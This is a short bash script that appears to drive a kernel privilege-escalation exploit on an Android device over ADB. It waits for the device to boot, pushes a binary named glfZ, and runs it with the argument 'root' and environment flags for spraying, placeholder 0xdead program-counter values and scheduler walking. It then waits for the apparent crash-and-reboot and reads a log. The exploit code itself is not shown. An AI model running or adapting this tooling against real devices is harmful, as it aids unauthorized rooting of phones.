#!/bin/bash
ADB="adb -s 192.168.31.142:5555"; BIN=/tmp/glf.e2
for t in $(seq 1 30); do timeout 8 $ADB connect >/dev/null 2>&1
  U=$(timeout 8 $ADB shell 'cut -d. -f1 /proc/uptime' 2>/dev/null|tr -d '\r')
  [ -n "$U" ] && [ "$U" -gt 40 ] 2>/dev/null && break; sleep 8; done
[ -z "$U" ] && { echo "no device"; exit 1; }
timeout 90 $ADB push $BIN /data/local/tmp/glfZ >/dev/null 2>&1
timeout 150 $ADB shell 'cd /data/local/tmp && rm -f gl12.log; G12_SIG_SPRAY=1 G12_SIG_SPIN=1 G12_SIG_PC=0xdead0000000000cc G12_SIG_RIGHT=0xdead0000000001cc G12_R1ONLY=1 G12_R1_PC=0xdead0000000000cc G12_R1_RIGHT=0xdead0000000001cc G12_TASK_FROM_CUR=1 G12_WALK_SCHED=1 G12_SKIP_TRIGGER=1 timeout 45 ./glfZ root > oT.txt 2>&1; echo rc=$?' 2>&1|tail -2
sleep 30
for i in $(seq 1 20); do timeout 8 adb connect 192.168.31.142:5555 >/dev/null 2>&1; U=$(timeout 8 adb -s 192.168.31.142:5555 shell 'cut -d. -f1 /proc/uptime' 2>/dev/null|tr -d '\r'); [ -n "$U" ] && [ "$U" -gt 40 ] 2>/dev/null && { echo "up=$U"; break; }; sleep 10; done
timeout 20 adb -s 192.168.31.142:5555 shell 'tail -3 /data/local/tmp/gl12.log 2>/dev/null' 2>&1|head -4
